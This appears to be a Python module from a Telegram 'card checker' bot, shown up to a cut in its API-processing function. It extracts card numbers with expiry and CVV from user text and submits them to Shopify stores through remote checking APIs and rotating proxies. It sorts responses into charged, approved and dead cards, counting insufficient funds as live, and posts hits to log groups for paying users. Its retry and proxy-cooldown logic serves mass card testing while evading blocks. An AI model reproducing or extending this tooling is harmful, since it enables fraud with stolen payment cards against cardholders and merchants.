from live_emoji import plan_badge, dev_badge
from privacy import protect
import asyncio
import aiohttp
import threading as _threading
import random
import re
import logging
import time
import string
import psycopg2.extras
import os
from datetime import datetime
from typing import Optional, Tuple, List
from io import BytesIO
from collections import deque
from html import escape as html_escape

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# AIogram Imports
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
from aiogram import types, F, Router, Bot
from aiogram.types import InlineKeyboardMarkup, InlineKeyboardButton
from aiogram.exceptions import TelegramBadRequest, TelegramForbiddenError
from aiogram.filters.callback_data import CallbackData

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# LOCAL IMPORTS
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
from database import is_gate_enabled, get_user_credits, update_credits, update_user_stats, get_db_connection, deduct_credits_atomic, increment_lifetime_stats, is_owner_user
from bin import get_bin_info
from sub import get_premium_status
from proxy import global_proxy_manager
from gates.caption import build_caption, build_log_caption, status_badge

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# CONFIGURATION & URLS
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

CUSTOM_CHARGED_EMOJI_IDS = [
    "5287658362660474522",
    "5287547831677112267",
    "5285373878145667586",
    "5287360712836928126",
    "5285024405246725814",
    "5335059614603945751",
    "5197350061012436657",
    "5307554373457440075",
    "5296742257146241213",
    "5285186510197381130",
    "5920279261217820923",
    "5920049201294610186",
    "5235630047959727475",
    "5402114808692626532",
    "5285181291812120474",
    "5283139309740765379",
    "5323415975444372303",
    "5323674506705785412",
    "6026218958900695642",
    "6026031174340579961",
    "6026088864341299395",
    "6023832365833392885",
    "5321167461280662157",
    "5364040533498932357",
    "5462902520215002477",
    "5800688138833629633",
    "5850479475652824718",
    "6170417452162225096",
    "6190572956293272876",
    "5321125250342083365",
    "5765013255709790048",
    "5192786142864356407",
    "5994295021040309628",
    "5231265132826343149",
    "6037083366438737901",
    "5348296214183950233",
    "5769120678963843265",
    "5274115261329322709",
    "5380111356227770863",
    "5206449705143262854",
    "5866429502426454515",
]

import itertools as _itertools
_charged_emoji_cycle = _itertools.cycle(CUSTOM_CHARGED_EMOJI_IDS)

def get_next_charged_emoji_id() -> str:
    return next(_charged_emoji_cycle)

CUSTOM_APPROVED_EMOJI_ID = "6100515480735321747"
CUSTOM_DECLINED_EMOJI_ID = "5273914604752216432"

# Responses that are counted as APPROVED (saved in the approved/live file).
APPROVED_RESPONSES = [
    "INSUFFICIENT_FUNDS",
    "3DS_REQUIRED",
    "INCORRECT_CVC",
    "INCORRECT_ZIP",
    "OTP_REQUIRED",
]

# CHARGED keywords
CHARGED_KEYWORDS = [
    "ORDER_PLACED", "CHARGED", "ORDER_PAID", "THANK YOU", "ORDER_SUBMITTED"
]

# DECLINED keywords
DECLINED_KEYWORDS = [
    "CARD_DECLINED", "EXPIRED_CARD", "INVALID_CARD", "CARD_NOT_SUPPORTED",
    "DO_NOT_HONOR", "LOST_CARD", "STOLEN_CARD", "PICKUP_CARD", "PICK_UP_CARD",
    "RESTRICTED_CARD", "SECURITY_VIOLATION", "TRANSACTION_NOT_ALLOWED",
    "TRANSACTION_NOT_PERMITTED", "INVALID_NUMBER", "INCORRECT_NUMBER",
    "WRONG_CVV", "DECLINED", "FRAUDULENT", "PAYMENT_FAILED",
    "PAYMENTS_CREDIT_CARD_GENERIC", "PAYMENTS_CREDIT_CARD_BRAND_NOT_SUPPORTED",
    "DECISION_RULE_BLOCK", "INVALID_PAYMENT_METHOD"
]

# ERROR keywords (rotation triggers)
ERROR_KEYWORDS = [
    "REQUIRED_ARTIFACTS_UNAVAILABLE",
    "MERCHANDISE_EXPECTED_PRICE_MISMATCH",
    "DELIVERY_NO_DELIVERY_STRATEGY_AVAILABLE",
    "DELIVERY_NO_DELIVERY_STRATEGY_AVAILABLE_FOR_MERCHANDISE_LINE",
    "PAYMENT_GATEWAY_VALIDATION_ERROR",
    "BOT_BLOCK",
    "CAPTCHA_REQUIRED",
    "RATE_LIMITED",
    "RATE_LIMITED_429",
    "THROTTLED",
    "PROXY_402",
    "PROXY_402_EXHAUSTED",
    "PROXY_AUTH_FAIL",
    "PROXY_CONNECT_FAIL",
    "CONN_ERR",
    "CONN_REFUSED",
    "DNS_FAIL",
    "CF_403",
    "NO_TOKEN",
    "NO_SESSION_TOKEN",
    "NO_SHOPIFY_PAYMENTS_GATEWAY",
    "GENERIC_ERROR",
    "UNKNOWN_ERROR",
    "MISMATCHED_BILL",
    "DELIVERY_OPTIONS_CHANGED",
    "DELIVERY_ADDRESS",
    "DELIVERY_ADDRESS_INVALID",
    "ORDER_TOTAL_CHANGED",
    "VALIDATION_CUSTOM",
    "TAX_NEW_TAX_MUST_BE_ACCEPTED",
    "ORDER_SUBTOTAL_IS_LESS_THAN",
    "INVALID_ADDRESS_LINE",
    "NO_DELIVERY_AVAILABLE",
    "CHECKOUT_WE_COULDNT_COMPLETE",
    "INVALID_INFO",
]

_RESULT_EMOJI = {"CHARGED": "💎", "APPROVED": "✅", "DEAD": "❌", "ERROR": "⚠️"}

def _export_emoji(card_data: dict, response) -> str:
    """Emoji for an exported result line, preferring the stored classification."""
    emoji = _RESULT_EMOJI.get(str(card_data.get('status', '')).upper())
    if emoji:
        return emoji
    r = str(response).upper()
    if "CHARGED" in r or "ORDER_PAID" in r or "ORDER_PLACED" in r or "ORDER_SUBMITTED" in r:
        return "💎"
    if any(x in r for x in (APPROVED_RESPONSES + ["APPROVED", "INVALID_CVC", "OTP_REQUIRED"])):
        return "✅"
    if any(x in r for x in (
        "TIMEOUT", "CONNECTION ERROR", "MAX RETRIES", "JSON DECODE",
        "INVALID API", "UNKNOWN ERROR", "PROXY ERROR", "SITE ERROR", "API ERROR",
    )):
        return "⚠️"
    return "❌"

def _display(value, default: str = "N/A") -> str:
    """None/empty-safe display value (bin.py maps JSON fields with data.get(),
    so a null response yields an existing key holding None)."""
    if value is None:
        return default
    text = str(value).strip()
    return text or default

HIT_LOG_GROUP_ID       = -1004360842523
CHARGED_LOG_GROUP_ID   = (-1004360842523, -1003948653216)
BOT = "https://t.me/StarkzchkBot"

BUTTON_LOCK_SECONDS = 30

MSH_SESSIONS  = {}
SESSION_LOCKS = {}

# ── Shared HTTP session for MSH API calls ──
_MSH_HTTP_SESSION = None

def _get_msh_http_session():
    global _MSH_HTTP_SESSION
    if _MSH_HTTP_SESSION is None or _MSH_HTTP_SESSION.closed:
        _MSH_HTTP_SESSION = aiohttp.ClientSession(
            timeout=aiohttp.ClientTimeout(total=60),
            connector=aiohttp.TCPConnector(limit=500, ssl=False)
        )
    return _MSH_HTTP_SESSION

# ── Session GC ──────────────────────────────────────────
# Results stay exportable for 24 h after a session finishes.
_MSH_SESSION_MAX_AGE = 86400

def _cleanup_msh_sessions():
    import time as _t
    cutoff = _t.time() - _MSH_SESSION_MAX_AGE
    dead = [
        sid for sid, s in list(MSH_SESSIONS.items())
        if s.get('status') in ('<b>Summary</b>', '<b>Stopped</b>') and s.get('start_time', 0) < cutoff
    ]
    for sid in dead:
        MSH_SESSIONS.pop(sid, None)
        SESSION_LOCKS.pop(sid, None)

def _start_msh_gc():
    import time as _t
    def _loop():
        while True:
            _t.sleep(600)
            try:
                _cleanup_msh_sessions()
            except Exception:
                pass
    _threading.Thread(target=_loop, daemon=True, name='msh_gc').start()

_start_msh_gc()

router = Router()

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# WORKING API ENDPOINTS (4 APIs)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
API_URLS = [
    "https://web-production-463b50e9.up.railway.app/shopify",
    "https://web-production-814849fe.up.railway.app/shopify",
    "https://web-production-e9506692.up.railway.app/shopify",
    "https://web-production-2b0349cc.up.railway.app/shopify",
]
API_BASE_URL = API_URLS[0]
API_KEY = "CHIRAG"

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# CALLBACK DATA
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

class MshResultCallback(CallbackData, prefix="mshr"):
    session_id:  str
    result_type: str

class MshStopCallback(CallbackData, prefix="mshs"):
    session_id: str


# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MASK PROXY FUNCTION (defined before use)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

def mask_proxy(proxy: str) -> str:
    """Mask a proxy string for logging."""
    try:
        if not proxy:
            return "None"
        if '@' in proxy:
            parts = proxy.split('@')
            if len(parts) == 2:
                return f"***@{parts[1]}"
        return proxy[:15] + "***" if len(proxy) > 15 else "***"
    except Exception:
        return "***"


# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# PROXY MANAGER CLASS
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

class ProxyManager:
    """
    Proxy Manager — Only fails on REAL proxy errors.
    """

    SUCCESS_RESPONSES = [
        'CARD_DECLINED', 'ORDER_PAID', 'CHARGED', 'APPROVED',
        'INSUFFICIENT_FUNDS', 'INVALID_CVC', 'INCORRECT_CVC',
        '3DS_REQUIRED', 'DS_REQUIRED', 'FRAUD_SUSPECTED', 'GENERIC_ERROR',
        'DO_NOT_HONOR', 'EXPIRED_CARD',
        'INCORRECT_ZIP', 'STOLEN_CARD', 'LOST_CARD',
        'INCORRECT_NUMBER', 'AMOUNT_TOO_SMALL',
        'TRANSACTION_NOT_ALLOWED', 'RESTRICTED_CARD'
    ]

    PROXY_ERROR_PATTERNS = [
        'connection error', 'connection refused', 'connection reset',
        'timeout', 'timed out', 'connect timeout',
        'could not resolve host', 'dns error', 'name resolution',
        'proxy authentication', 'auth failed', '407',
        'tunnel failed', 'socks error', 'ssl error',
        'network unreachable', 'host unreachable',
        'connection aborted', 'broken pipe', 'socket error',
        'too many redirects', 'redirect loop',
        'ECONNREFUSED', 'ECONNRESET', 'ETIMEDOUT', 'ENOTFOUND',
        'proxy error', 'bad gateway'
    ]

    def __init__(self, proxies_list: List[str], session_id: str):
        self.session_id  = session_id
        self.raw_proxies = list(set(proxies_list))

        self.all_proxies = [self._normalize_proxy(p) for p in self.raw_proxies]
        self.all_proxies = [p for p in self.all_proxies if p]

        self.proxy_queue    = deque(self.all_proxies)
        self.failed_proxies = {}
        self.success_counts = {proxy: 0 for proxy in self.all_proxies}
        self.total_uses     = 0
        self.cooldown_seconds = 60

        logging.info(
            f"[ProxyManager] Initialized with {len(self.all_proxies)} "
            f"normalized proxies for session {session_id}"
        )

    def _normalize_proxy(self, proxy: str) -> Optional[str]:
        if not proxy or not proxy.strip():
            return None

        proxy = proxy.strip()

        # If proxy contains multiple proxies (space/comma separated), take only the first
        if ' ' in proxy or ',' in proxy:
            # Split by space or comma and take first valid part
            for part in re.split(r'[\s,]+', proxy):
                part = part.strip()
                if part and self._is_valid_proxy_format(part):
                    proxy = part
                    break

        if proxy.startswith(('http://', 'https://')):
            return proxy
        if proxy.startswith('socks5://'):
            return 'http://' + proxy[9:]
        if '@' in proxy and ':' in proxy.split('@')[0]:
            return f'http://{proxy}'

        parts = proxy.split()
        if len(parts) == 4:
            user, pwd, host, port = parts
            return f'http://{user}:{pwd}@{host}:{port}'

        if ':' in proxy and '@' not in proxy:
            parts = proxy.split(':')
            if len(parts) == 2 and parts[1].isdigit():
                return f'http://{proxy}'

        return f'http://{proxy}'

    def _is_valid_proxy_format(self, proxy: str) -> bool:
        """Check if proxy string has a valid format."""
        if not proxy or not proxy.strip():
            return False
        proxy = proxy.strip()
        # Must have host:port at minimum
        if proxy.startswith(('http://', 'https://')):
            return '@' in proxy or ':' in proxy.split('://')[-1]
        if '@' in proxy and ':' in proxy.split('@')[-1]:
            return True
        if ':' in proxy and '@' not in proxy:
            parts = proxy.split(':')
            return len(parts) >= 2 and parts[-1].isdigit()
        return False

    def get_next_proxy(self) -> Optional[Tuple[str, bool]]:
        if not self.all_proxies:
            return None, False

        current_time = time.time()
        attempts     = 0
        max_attempts = len(self.all_proxies) * 2

        while attempts < max_attempts:
            if not self.proxy_queue:
                self.proxy_queue = deque(self.all_proxies)

            proxy = self.proxy_queue.popleft()

            if proxy in self.failed_proxies:
                fail_data      = self.failed_proxies[proxy]
                cooldown_until = fail_data.get('cooldown_until', 0)

                if current_time < cooldown_until:
                    self.proxy_queue.append(proxy)
                    attempts += 1
                    continue
                else:
                    del self.failed_proxies[proxy]

            self.proxy_queue.append(proxy)
            self.total_uses += 1
            return proxy, True

        if self.failed_proxies:
            best_proxy = min(
                self.failed_proxies.keys(),
                key=lambda p: self.failed_proxies[p].get('cooldown_until', float('inf'))
            )
            logging.warning(
                f"[ProxyManager] All proxies in cooldown, forcing {mask_proxy(best_proxy)}"
            )
            self.total_uses += 1
            return best_proxy, True

        return None, False

    def report_success(self, proxy: str):
        if proxy in self.success_counts:
            self.success_counts[proxy] += 1
        else:
            self.success_counts[proxy] = 1

        if proxy in self.failed_proxies:
            del self.failed_proxies[proxy]

    def is_real_proxy_error(self, api_response: str, http_status: Optional[int] = None) -> bool:
        response_lower = api_response.lower() if api_response else ''

        for success_indicator in self.SUCCESS_RESPONSES:
            if success_indicator.lower() in response_lower:
                return False

        if '429' in response_lower or 'too many requests' in response_lower:
            return False

        if any(x in response_lower for x in ['no available products', 'not shopify', 'site requires login']):
            return False

        if 'step ' in response_lower and ('failed' in response_lower or 'error' in response_lower):
            return False

        if any(x in response_lower for x in ['receipt', 'could not extract', 'missing']):
            return False

        if http_status and http_status in [200, 201, 400, 401, 402, 403, 422, 500]:
            return False

        for error_pattern in self.PROXY_ERROR_PATTERNS:
            if error_pattern in response_lower:
                return True

        return False

    def report_result(self, proxy: str, api_response: str, http_status: Optional[int] = None):
        current_time = time.time()

        if self.is_real_proxy_error(api_response, http_status):
            if proxy not in self.failed_proxies:
                self.failed_proxies[proxy] = {
                    'fail_count':    0,
                    'first_fail':    current_time,
                    'last_fail':     current_time,
                    'cooldown_until': 0
                }

            fail_data = self.failed_proxies[proxy]
            fail_data['fail_count'] += 1
            fail_data['last_fail']   = current_time

            fail_count          = fail_data['fail_count']
            cooldown_multipliers = [15, 30, 60, 120, 300]
            multiplier_index    = min(fail_count - 1, len(cooldown_multipliers) - 1)
            cooldown_duration   = cooldown_multipliers[multiplier_index]

            fail_data['cooldown_until'] = current_time + cooldown_duration

            logging.warning(
                f"[ProxyManager] Proxy FAILED (real error): {mask_proxy(proxy)} "
                f"(#{fail_count}) Cooldown: {cooldown_duration}s | Response: {api_response[:80]}"
            )
        else:
            self.report_success(proxy)
            logging.debug(
                f"[ProxyManager] Proxy OK: {mask_proxy(proxy)} | "
                f"Response: {api_response[:60]}"
            )

    def get_stats(self) -> dict:
        active_count = len([p for p in self.all_proxies if p not in self.failed_proxies])
        failed_count = len(self.failed_proxies)
        return {
            'total_proxies':      len(self.all_proxies),
            'active':             active_count,
            'failed':             failed_count,
            'total_uses':         self.total_uses,
            'success_distribution': dict(self.success_counts)
        }

    def get_available_count(self) -> int:
        current_time = time.time()
        available = 0
        for proxy in self.all_proxies:
            if proxy in self.failed_proxies:
                if current_time >= self.failed_proxies[proxy].get('cooldown_until', 0):
                    available += 1
            else:
                available += 1
        return available


def build_user_link(user_obj) -> str:
    """
    Returns a properly clickable HTML hyperlink for the user.
    """
    name = html_escape(user_obj.first_name or "User")
    if user_obj.username:
        return f'<a href="https://t.me/{html_escape(user_obj.username)}">{name}</a>'
    return f'<a href="tg://user?id={user_obj.id}">{name}</a>'


# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# CARD EXTRACTION FUNCTIONS
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

def parse_card_details(card_string: str) -> Optional[Tuple[str, str, str, str]]:
    card_string = card_string.strip()
    patterns = [
        r'^(\d{13,19})\|(\d{1,2})\|(\d{2,4})\|(\d{3,4})$',
        r'^(\d{13,19})\/(\d{1,2})\/(\d{2,4})\/(\d{3,4})$',
        r'^(\d{13,19}):(\d{1,2}):(\d{2,4}):(\d{3,4})$',
        r'^(\d{13,19})\s+(\d{1,2})\s+(\d{2,4})\s+(\d{3,4})$',
        r'^(\d{13,19})\/(\d{1,2})\|(\d{2,4})\|(\d{3,4})$',
        r'^(\d{13,19})\|(\d{1,2})\/(\d{2,4})\|(\d{3,4})$',
        r'^(\d{13,19})\|(\d{1,2}):(\d{2,4}):(\d{3,4})$',
        r'^(\d{13,19})\s*\|\s*(\d{1,2})\s*\|\s*(\d{2,4})\s*\|\s*(\d{3,4})$',
        r'^(\d{13,19})\s*\/\s*(\d{1,2})\s*\/\s*(\d{2,4})\s*\/\s*(\d{3,4})$',
        r'^(\d{13,19})\s*:\s*(\d{1,2})\s*:\s*(\d{2,4})\s*:\s*(\d{3,4})$',
        r'^(\d{13,19})\s*=\s*(\d{1,2})\s*=\s*(\d{2,4})\s*=\s*(\d{3,4})$',
        r'^\/[a-zA-Z]+\s+(\d{13,19})\s*\|\s*(\d{1,2})\s*\|\s*(\d{2,4})\s*\|\s*(\d{3,4})',
        r'^\/[a-zA-Z]+\s+(\d{13,19})\s*\/\s*(\d{1,2})\s*\/\s*(\d{2,4})\s*\/\s*(\d{3,4})',
        r'^\/[a-zA-Z]+\s+(\d{13,19})\s+(\d{1,2})\s+(\d{2,4})\s+(\d{3,4})',
        r'(\d{13,19})\s*\|\s*(\d{1,2})\s*\|\s*(\d{2,4})\s*\|\s*(\d{3,4})',
        r'(\d{13,19})\s*\/\s*(\d{1,2})\s*\/\s*(\d{2,4})\s*\/\s*(\d{3,4})',
        r'(\d{13,19})\s*:\s*(\d{1,2})\s*:\s*(\d{2,4})\s*:\s*(\d{3,4})',
        r'(\d{13,19})\s+(\d{1,2})\s+(\d{2,4})\s+(\d{3,4})',
        r'(\d{13,19})\s*=\s*(\d{1,2})\s*=\s*(\d{2,4})\s*=\s*(\d{3,4})',
    ]

    for pattern in patterns:
        match = re.search(pattern, card_string)
        if match:
            groups = match.groups()
            if len(groups) == 5 and pattern.startswith(r'^\/[a-zA-Z]+\s+'):
                cc, mm, yy, cvv = groups[1], groups[2], groups[3], groups[4]
            elif len(groups) == 4:
                cc, mm, yy, cvv = groups
            else:
                continue
            month = mm.zfill(2)
            if len(yy) == 4:
                yy = yy[2:]
            return cc, month, yy, cvv
    return None


def extract_cards_from_text(text: str) -> List[str]:
    patterns = [
        r'(\d{13,19})\s*\|\s*(\d{1,2})\s*\|\s*(\d{2,4})\s*\|\s*(\d{3,4})',
        r'(\d{13,19})\s*\/\s*(\d{1,2})\s*\/\s*(\d{2,4})\s*\/\s*(\d{3,4})',
        r'(\d{13,19})\s*:\s*(\d{1,2})\s*:\s*(\d{2,4})\s*:\s*(\d{3,4})',
        r'(\d{13,19})\s+(\d{1,2})\s+(\d{2,4})\s+(\d{3,4})',
        r'(\d{13,19})\s*=\s*(\d{1,2})\s*=\s*(\d{2,4})\s*=\s*(\d{3,4})',
        r'(\d{13,19})\s*\/\s*(\d{1,2})\s*\|\s*(\d{2,4})\s*\|\s*(\d{3,4})',
        r'(\d{13,19})\s\|\s*(\d{1,2})\s*\/\s*(\d{2,4})\s*\|\s*(\d{3,4})',
        r'(\d{13,19})\s(\d{1,2})\/(\d{2,4})\s(\d{3,4})',
    ]
    cards = []
    for pattern in patterns:
        matches = re.findall(pattern, text)
        for match in matches:
            if len(match) == 4:
                card_number, month, year, cvv = match
                month = month.zfill(2)
                if len(year) == 4:
                    year = year[2:]
                card_string = f"{card_number}|{month}|{year}|{cvv}"
                if card_string not in cards:
                    cards.append(card_string)
    return cards


# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# HELPERS
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

def log_hit_to_mshh(user_id, username, first_name):
    try:
        with open("mshh.txt", "a", encoding="utf-8") as f:
            u_name = username if username else "None"
            f_name = first_name if first_name else "Unknown"
            f.write(f"{user_id}|{u_name}|{f_name}\n")
    except Exception as e:
        logging.error(f"Error writing to mshh.txt: {e}")


RETRY_ERRORS = [
    'r4 token empty', 'payment method is not shopify!', 'r2 id empty',
    'product not found', 'hcaptcha detected', 'tax ammount empty',
    'del ammount empty', 'product id is empty', 'py id empty',
    'clinte token', 'hcaptcha_detected', 'receipt_empty', 'na',
    'site error! status: 429', 'site requires login!', 'failed to get token',
    'no valid products', 'not shopify!', 'site not supported for now!',
    'connection error', 'connection error!', 'error processing card',
    '504', 'server error', 'client error', 'failed',
    'token not found', 'invalid_response', 'resolve', 'item', 'curl error',
    'could not resolve host', 'connect tunnel failed',
    'timeout', 'proxy error',
    'step 0 failed', 'step 1 failed', 'step 2 failed', 'step 3 failed',
    'step 4 failed', 'step 5 failed', 'step 6 failed', 'step 7 failed',
    'step 8 failed', 'step 9 failed', 'step 10 failed',
    'no available products found',
    'could not extract receiptid',
    'could not extract signedhandles',
    'receiptid missing',
    'response missing receiptid',
    'products.json',
    'returned status 429',
    'returned status 500',
    'returned status 502',
    'returned status 503',
    'returned status 504',
    'store incompatible',
    'extract signedHandles',
    'missing receiptId',
    'Error:',
    "INVALID_PAYMENT_METHOD",
    "Site not supported",
    "MERCHANDISE_EXPECTED_PRICE_MISMATCH",
    "DELIVERY_DELIVERY_LINE_DETAIL_CHANGED",
    "PAYMENT_FAILED",
    'INVENTORY_FAILURE',
    'PAYMENTS_CREDIT_CARD_GENERIC',
    'PAYMENTS_CREDIT_CARD_BRAND_NOT_SUPPORTED',
    'PAYMENTS_CREDIT_CARD_VERIFICATION_VALUE_INVALID_FOR_CARD_TYPE',
    'Site Error (retried 20x): API Error: HTTP 429',
    'Site Error (retried 20x)',
    'Site Error',
    'PAYMENTS_CREDIT_CARD_SESSION_ID',
    'Site Error (retried 20x): Step 1 failed: POST /cart/add.js returned status 503',
    'Site Error (retried 20x): API Error: HTTP 400',
    'Site Error (retried 20x): PAYMENTS_CREDIT_CARD_GENERIC',
    'VALIDATION_CUSTOM',
    'PAYMENTS_PAYMENT_FLEXIBILITY_TERMS_ID_MISMATCH',
    'TAX_NEW_TAX_MUST_BE_ACCEPTED',
    'PAYMENTS_POSITIVE_AMOUNT_EXPECTED',
    'MISMATCHED_BILL',
    'PROXY_DEAD',
    'BUYER_IDENTITY_PRESENTMENT_CURRENCY_DOES_NOT_MATCH',
    'WAITING_PENDING_TERMS',
    'DELIVERY_NO_DELIVERY_STRATEGY_AVAILABLE_FOR_MERCHANDISE_LINE',
    'MERCHANDISE_OUT_OF_STOCK',
    ' Site Error (retried 20x): Step 0 failed: GET https://0211h0-ei.myshopify.com/products.json?limit=250 returned status 429',
    '429',
    'returned status 429',
    'NO_PRODUCT',
    'no shipping handle obtained',
    'UNKNOWN',
    'FAKE_APPROVAL_DETECTED',
    '<b>Proxy Dead!</b>',
    'ARTIFACT_DISSATISFACTION',
    'exceeded 60 poll attempts',
    'CAPTCHA_METADATA_MISSING',
    'DELIVERY_ADDRESS2_REQUIRED',
    'PAYMENTS_TERMS_CHANGED',
    #'GENERIC_ERROR',
    'PATMENTS_METHOD',
    'TOKENIZATION_ERROR',
    #'CART_ERROR',
    'SITE_ERROR',
    'ORDER_SUBTOTAL_IS_LESS_THAN',
    'INVALID_ADDRESS_LINE',
    'NO_DELIVERY_AVAILABLE',
    'CHECKOUT_WE_COULDNT_COMPLETE',
    'INVALID_INFO',
    'TAX_TAX_INCLUSIVITY_MISMATCH',
    'PAYMENTS_CREDIT_CARD_VERIFICATION_VALUE_INVALID_FOR_CARD_TYPE',
    'the minimum value for your order is',
    'package protection can\'t be purchased on its own',
    'throttled',
    'INCORRECT_ADDRESS',
    'cf_chl_opt',
]

REACTIONS = [
    "airkiss", "blush", "brofist", "celebrate", "cheers", "clap",
    "cool", "cuddle", "dance", "handhold", "happy", "hug",
    "kiss", "laugh", "lick", "love", "nervous", "nom",
    "nuzzle", "nyah", "pat", "peek", "shy", "sip",
    "sleep", "smile", "smug", "sorry", "thumbsup",
    "tickle", "tired", "wave", "wink", "yay", "yes"
]


def is_session_stopped(session_id: str) -> bool:
    session = MSH_SESSIONS.get(session_id)
    if not session:
        return True
    return session.get('status') == "<b>Stopped</b>"


def is_buttons_locked(session_id: str) -> bool:
    session = MSH_SESSIONS.get(session_id)
    if not session:
        return False
    elapsed = time.time() - session.get('start_time', 0)
    return elapsed < BUTTON_LOCK_SECONDS


def get_remaining_lock(session_id: str) -> int:
    session = MSH_SESSIONS.get(session_id)
    if not session:
        return 0
    elapsed   = time.time() - session.get('start_time', 0)
    remaining = BUTTON_LOCK_SECONDS - elapsed
    return max(0, int(remaining) + 1)


async def get_anime_gif():
    import aiohttp
    reaction = random.choice(REACTIONS)
    api_url  = f"https://api.otakugifs.xyz/gif?reaction={reaction}"
    try:
        async with aiohttp.ClientSession() as session:
            async with session.get(api_url, timeout=10) as resp:
                if resp.status == 200:
                    data = await resp.json()
                    return data.get("url")
    except Exception as e:
        logging.error(f"Error fetching anime gif: {e}")
    return (
        "https://media.giphy.com/media/v1.Y2lkPTc5MGI3NjExM3Z6eXF6eXF6eXF6eXF6eXF6"
        "SZlcD12MV9pbnRlcm5hbF9naWZfYnlfaWQmY3Q9Zw/LdOyjZ7hx5S3yCjQ8I/giphy.gif"
    )


async def get_user_plan_name(user_id):
    is_premium, _ = get_premium_status(user_id)
    if is_premium:
        try:
            def _sync_fetch():
                conn   = get_db_connection()
                cursor = conn.cursor(cursor_factory=psycopg2.extras.RealDictCursor)
                cursor.execute(
                    "SELECT plan FROM receipts WHERE user_id = %s ORDER BY purchased_on DESC LIMIT 1",
                    (user_id,)
                )
                row = cursor.fetchone()
                conn.close()
                return row['plan'].upper() if row else "PREMIUM"
            return await asyncio.to_thread(_sync_fetch)
        except Exception as e:
            logging.error(f"Error fetching plan name: {e}")
        return "PREMIUM"
    return "FREE"


def luhn_check(card_number: str) -> bool:
    card_number = str(card_number).strip()
    if not card_number.isdigit():
        return False
    total          = 0
    reverse_digits = card_number[::-1]
    for i, char in enumerate(reverse_digits):
        digit = int(char)
        if i % 2 == 1:
            digit *= 2
            if digit > 9:
                digit -= 9
        total += digit
    return total % 10 == 0


def is_expired(mm: str, yy: str) -> bool:
    try:
        current_date  = datetime.now()
        current_year  = current_date.year % 100
        current_month = current_date.month
        exp_year      = int(yy)
        exp_month     = int(mm)
        if exp_year < current_year:
            return True
        elif exp_year == current_year:
            if exp_month < current_month:
                return True
        return False
    except ValueError:
        return True


def get_sites():
    sites = []
    try:
        if os.path.exists("sites.txt"):
            with open("sites.txt", "r", encoding="utf-8", errors="ignore") as f:
                sites = [line.strip() for line in f if line.strip()]
    except Exception as e:
        logging.error(f"Error reading sites.txt: {e}")
    return sites


def get_user_display(user_obj, plan_name):
    return f"{user_obj.first_name} ({plan_name})"


# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# API PROCESSING FUNCTION
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

async def process_card_api(
    cc: str, mes: str, ano: str, cvv: str, site: str, proxy: str, api_base: Optional[str] = None
) -> Tuple[bool, str, str, str, str, str, str, int]:
    """
    Process card using the API endpoint.

    Returns:
        Tuple of (success, message, url, gateway, price, currency, proxy_status, http_status)
    """
    import aiohttp
    from urllib.parse import quote

    base = api_base or API_BASE_URL
    cc_formatted = f"{cc}|{mes}|{ano[-2:]}|{cvv}"
    
    # Ensure proxy is a single valid proxy URL
    if proxy and (' ' in proxy or ',' in proxy):
        # Take only the first proxy if multiple are somehow concatenated
        for part in re.split(r'[\s,]+', proxy):
            part = part.strip()
            if part and part.startswith(('http://', 'https://')):
                proxy = part
                break
    
    api_url = f"{base}?site={quote(site)}&cc={quote(cc_formatted)}&proxy={quote(proxy)}&key={API_KEY}"

    logging.debug(f"[API] Processing {cc[:6]}**** via {mask_proxy(proxy)}")

    http_status = None

    try:
        _http = _get_msh_http_session()
        async with _http.get(api_url) as response:
            http_status = response.status

            if response.status == 200:
                data = await response.json()

                gateway = data.get("Gate", "Shopify Payments")
                raw_price = data.get("Price", "0.00")
                api_response = data.get("Response", "Unknown Error")
                charged = data.get("Charged", "False").lower() == "true"
                approved = data.get("Approved", "False").lower() == "true"

                success = charged or approved
                proxy_status = "Unknown"

                # Parse price and currency from API response
                price_str = str(raw_price).strip()
                currency = "USD"
                price = price_str
                currencies = ("USD", "EUR", "GBP", "INR", "CAD", "AUD", "NZD", "CHF", "JPY", "SGD", "HKD", "PKR", "BDT", "MYR", "IDR", "PHP", "THB", "VND", "KRW", "CNY", "HKD", "TWD", "AED", "SAR", "QAR", "KWD", "BHD", "OMR", "EGP", "TRY", "ZAR", "BRL", "MXN", "ARS", "CLP", "COP", "PEN", "PLN", "CZK", "HUF", "RON", "BGN", "HRK", "SEK", "NOK", "DKK", "ISK", "RUB", "UAH", "GEL", "AZN", "KZT", "UZS", "$", "€", "£", "₹", "₽", "¥", "₩")
                found_curr = None
                for curr in currencies:
